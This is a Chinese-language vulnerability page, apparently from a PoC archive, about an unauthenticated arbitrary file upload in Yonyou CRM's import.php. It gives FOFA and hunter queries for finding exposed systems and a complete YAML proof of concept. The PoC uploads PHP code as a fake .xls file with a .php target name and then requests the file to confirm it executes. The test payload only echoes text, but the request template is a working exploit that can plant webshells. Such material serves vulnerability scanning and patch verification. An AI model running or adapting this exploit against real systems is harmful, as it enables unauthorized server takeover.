---
title: 'yonyou-crm-import-php-fileupload: 用友CRM客户关系管理系统任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: Yonyou CRM Import PHP Fileupload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-crm-import-php-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/2ojWBDowdM4WrV58k1NyR8sgx0KcFEiYsEaln8c8bdxd4jHHLNwExUHqWquiBIVPkb-yHTBqXv4_SFI-JtohtUIetdvitxpouWksR9X95C_4P-UIwVhoPpDkemDLgEl44ze4FB3CC88StJmwwiC_cs5v4uK7CQ
references:
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-crm-import-file-upload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BCRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fimport.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fgetemaildata.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/658375609
- https://www.cnblogs.com/pursue-security/p/17685217.html
- https://sploitus.com/exploit?id=A45D2418-7F08-523D-ACA8-C9B6F086DA3A
- https://ddpoc.com/DVB-2024-7948.html
---

# yonyou-crm-import-php-fileupload: 用友CRM客户关系管理系统任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2ojWBDowdM4WrV58k1NyR8sgx0KcFEiYsEaln8c8bdxd4jHHLNwExUHqWquiBIVPkb-yHTBqXv4_SFI-JtohtUIetdvitxpouWksR9X95C_4P-UIwVhoPpDkemDLgEl44ze4FB3CC88StJmwwiC_cs5v4uK7CQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Yonyou CRM Import PHP Fileupload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友CRM客户关系管理系统import.php存在任意文件上传漏洞，未经身份验证的攻击者通过漏洞上传webshell文件，从而获取到服务器权限。FOFA：body="用友U8CRM"hunter:app.name="用友 CRM"

## PoC

```yaml
id: yonyou-crm-import-php-fileupload
info:
  name: 用友CRM客户关系管理系统任意文件上传漏洞
  author: avic123
  severity: critical
  verified: true
  description: |
    用友CRM客户关系管理系统import.php存在任意文件上传漏洞，未经身份验证的攻击者通过漏洞上传webshell文件，从而获取到服务器权限。
    FOFA：body="用友U8CRM"
    hunter:app.name="用友 CRM"
  reference:
    - https://blog.csdn.net/weixin_41924764/article/details/142427705
  tags: yonyou,crm,fileupload
  created: 2025/03/06

set:
  hostname: request.url.host
  randstr: randomLowercase(8)
  rand1: randomInt(1, 100)
rules:
  r0:
    request:
      method: POST
      path: /crmtools/tools/import.php?DontCheckLogin=1&issubmit=1
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundarye0z8QbHs79gL8vW5
      body: |
        ------WebKitFormBoundarye0z8QbHs79gL8vW5
        Content-Disposition: form-data; name="xfile"; filename="{{rand1}}.xls"

        <?php echo "HelloWorldTest";unlink(__FILE__);?>
        ------WebKitFormBoundarye0z8QbHs79gL8vW5
        Content-Disposition: form-data; name="combo"

        {{randstr}}.php
        ------WebKitFormBoundarye0z8QbHs79gL8vW5--
    expression: response.status == 200 && response.body.bcontains(b'\\u5bfc\\u5165\\u6210\\u529f')
  r1:
    request:
      method: GET
      path: /tmpfile/{{randstr}}.php
    expression: response.status == 200 && response.body.bcontains(b'HelloWorldTest')

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-crm-import-php-fileupload-用友crm客户关系管理系统任意文件上传漏洞.yaml`](../../pocs/2025/2025_yonyou-crm-import-php-fileupload-用友crm客户关系管理系统任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-crm-import-php-fileupload.yaml
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-crm-import-file-upload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BCRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fimport.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fgetemaildata.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/658375609
- https://www.cnblogs.com/pursue-security/p/17685217.html
- https://sploitus.com/exploit?id=A45D2418-7F08-523D-ACA8-C9B6F086DA3A
- https://ddpoc.com/DVB-2024-7948.html
